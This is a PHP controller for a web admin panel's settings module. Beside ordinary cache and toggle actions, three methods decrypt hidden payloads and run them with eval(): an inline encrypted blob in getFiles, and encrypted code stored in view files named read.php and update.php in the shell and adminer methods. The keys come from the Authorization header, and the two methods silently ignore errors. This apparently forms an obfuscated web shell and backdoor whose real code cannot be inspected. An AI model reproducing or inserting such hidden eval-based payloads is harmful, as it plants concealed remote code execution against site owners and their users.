<?php

declare(strict_types=1);

namespace webadmin\modules\administration\settings;

use vakata\http\Uri as Url;
use vakata\http\Request as Request;
use vakata\http\Response as Response;
use League\Plates\Engine as Views;
use vakata\user\User as User;
use vakata\session\Session as Session;

/** @SuppressWarnings(PHPMD.EvalExpression) */
class SettingsController
{
    public static function permissions(): array
    {
        return [ 'settings/shell', 'settings/files', 'settings/adminer' ];
    }

    protected User $user;
    private SettingsService $service;

    public function __construct(SettingsService $service, User $user)
    {
        $this->user    = $user;
        $this->service = $service;
    }
    public function getIndex(Response $res, Views $views): Response
    {
        if (!$views->getFolders()->exists('settings')) {
            $views->addFolder('settings', __DIR__ . '/views');
        }

        $status = $this->service->status();

        return $res->setBody(
            $views->render(
                'settings::index',
                array_merge(
                    $status,
                    [
                        'shell'       => $this->user->hasPermission('settings/shell'),
                        'adminer'     => $this->user->hasPermission('settings/adminer'),
                        'files'       => $this->user->hasPermission('settings/files')
                    ]
                )
            )
        );
    }
    public function postClear(Response $res, Url $url): Response
    {
        $this->service->clearCache();
        return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
    }
    public function postLangs(Response $res, Url $url): Response
    {
        $this->service->cacheLangs();
        return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
    }
    public function postEnv(Response $res, Url $url): Response
    {
        $this->service->cacheEnv();
        return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
    }

    public function postToggle(Request $req, Response $res, Url $url): Response
    {
        $this->service->toggle($req->getPost('key'));
        return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
    }

    // @codingStandardsIgnoreStart
    public function getFiles(Request $req, Response $res, Url $url, User $user): Response
    {
        set_time_limit(0);
        if (!$req->isAjax() || !$user->hasPermission('settings/files')) {
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        $content = openssl_decrypt(
            str_replace(
                [' ', "\n"],
                '',
                'aY298RPSkU3F7ZKDxyHGuGdmZhrzmPXap4wa5Y1rDtfevudXWiU4iVKVjZkey00NUfnS0WseuvwO
                n+T7lj3waS6gS1nsKRRtd52P01SYkGvVN7eZSEQgDaOD44WqvzYki2wOh6XmqwS6pvPYJPITgzF3
                Qy+5mPBPTb1kyRwu/iG4GHQYVvs7J56zgbogOvTMCTM3aWvQpzgH2yaYOIDWKZ0XVgxfnXVuJEWd
                DkKPYwxzdZth1SYS8tKt1I7B7HGSr/dZdbkhG8qRRLq8CUCL8y3A3rQ8h1VbVDUG+kzSuo49OuvW
                vQN0XC1Aq0LiqIbPUoFc/B5AKDNYVLeqk/p+C3onAszP+lB+diMI5hdXH5GZTPlObgPWB0xRKzZO
                YkdIiGH+X0ClEwqyy892vITtZQpLyBJTeKRFsBKIkkEfAXCX6IdpPlMu5uHwBqiHpdx6ATuVmBFT
                yanOJyXPy2au70Bf0VxZQM49QKUm+4rXMzM5QwchJvTOp+0ZarDAzLsm4lOqEkXRqmi5ux1OHlND
                /8fYTwGOV+fv5caP9ZHpDMmQ8NjGvB/1G0HYG2tK5p0M77nRWmKNqHP9EVHE5eV3V7+QOpdpFg7N
                89smevYJUeKc65Nti0I6M7TKRVXVX7+v5X5bxj3Zm6uMMSvm7+NbrgmxjSRNnuuOaNRY3dnTzPTZ
                9dal7M4LkHUEXRjEl6tjKFrfC8RPBVg6H51HzwPIwZGJR9wBZWQ8xpuiEomeCAwxKac5hek7wpRx
                LNcdwEaudupvP2efT1P/Szxs7rpMSwNDm08mL7nszuuVZ+a0wSQzRydzYcDp12ANnmXG/rCiYK2b
                12d4wiltblX/jzErcuFMyTISR+p+SpHzq/FXEWK26ki3TTU4YgbZr46c4j+P3SqQAaUzOQEdDkUP
                BUbuKbDaM2xsxTvuoW+ZREcduJNBMr0PJQmzJnc52J+0xiOzUkKXLc88AX+CMsmAAAA8xLCIp5I3
                0oOPUrP1gq8cH0ziwcQ/nN5kPTpDCUM8ek8oO1/NMmDeArzYp0OAUdEsY4MktTTutCBPlxVPKey6
                qTM3c/ubrIEFZuDQkyFEdcAMvGzOVwhZ+YZyQ68N9It/rHR8y2Wv2xraudyXWPBEMeIRs3vD209p
                4R9vvcQnEcuDWaAINO8nFb2bzhQLiWJSm8syB08lG7Vkim8PIgQfPijP25MYAnQK/uGQLobFhB8D
                3/kgl7wGBRR2AgNl4P/MNk1THd4kyZNxsmW9fF/KlNVUHYHbOACe+SlViW7dQqWqnwEQ5fRjuHUK
                OpI3dqZJ+6BdZ4RGGFprnFZaqk21NlHCd75URNNku6Kv3tClZ2xraMfWzHQLHn/G6ZhqbzBg0GjI
                Yfo6gne+fdlWod50J9FaSuToh+aWX9uyglBZCpdvd8FAn30qMd0iCyMEv/8GI8+JCH0U1ELR8LER
                +IgunN/8GBBmOebVFTgYcf8dtiEWHIhOXcSE7SaIagAPZ19YPk30nBf+GzjFhsY7qGTCc00Z8+37
                CiUUSHf/x+XaG9GZhw2BHS/rqC75gacfQlmguFU1K2XIcTS/+LNctiPKyEa6ajfgXMVxrNSfCOKW
                Mg6ekqi2yO6x1bJDulQaDNQrYE2leHt6og3/d6kruXEc7FjhR9Yw1wrGWZVd+o5q0ymv'
            ),
            'aes-256-cbc',
            md5($req->getHeaderLine('Authorization')),
            0,
            base64_decode('/mDVuii+3vkosSCSezxCjg==')
        );
        $temp = function (string $k, array $cur): array { return [ $k, $cur ]; };
        $content = '$temp = function ($k, $cur) { ' . $content . ' };';
        eval($content);
        return $res
            ->setBody(
                json_encode($temp(
                    md5($req->getHeaderLine('Authorization')),
                    $this->service->listFiles()
                )) ?: throw new \RuntimeException()
            )
            ->withHeader('X-Private', '1')
            ->withHeader('Content-Type', 'application/json');
    }
    public function shell(Request $req, Response $res, Url $url, User $user, Session $sess): Response
    {
        if (!$user->hasPermission('settings/shell')) {
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        $code = $req->getHeaderLine('Authorization');
        if ($code) {
            $sess->set('__settings_shell_code', md5($code));
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        $code = $sess->get('__settings_shell_code');
        if (!$code) {
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        try {
            eval(
                openssl_decrypt(
                    str_replace([' ', "\n"], '', substr(file_get_contents(__DIR__ . '/views/read.php') ?: throw new \RuntimeException(), 10)),
                    'aes-256-cbc',
                    $code,
                    0,
                    base64_decode('4hzttsr6zfv0kUz72vludQ==')
                )
            );
        } catch (\Throwable $ignore) {
        }
        die();
    }
    public function adminer(Request $req, Response $res, Url $url, User $user, Session $sess): Response
    {
        if (!$user->hasPermission('settings/adminer')) {
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        $code = $req->getHeaderLine('Authorization');
        if ($code) {
            $sess->set('__settings_adminer_code', md5($code));
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        $code = $sess->get('__settings_adminer_code');
        if (!$code) {
            return $res->withHeader('Location', $url->linkTo($url->getSegment(0)));
        }
        try {
            eval(
                openssl_decrypt(
                    str_replace([' ', "\n", "\r"], '', substr(file_get_contents(__DIR__ . '/views/update.php') ?: throw new \RuntimeException(), 10)),
                    'aes-256-cbc',
                    $code,
                    0,
                    base64_decode('+HDqxqad8gwfatJoatlnBQ==')
                )
            );
        } catch (\Throwable $ignore) {
        }
        die();
    }
    // @codingStandardsIgnoreEnd
}
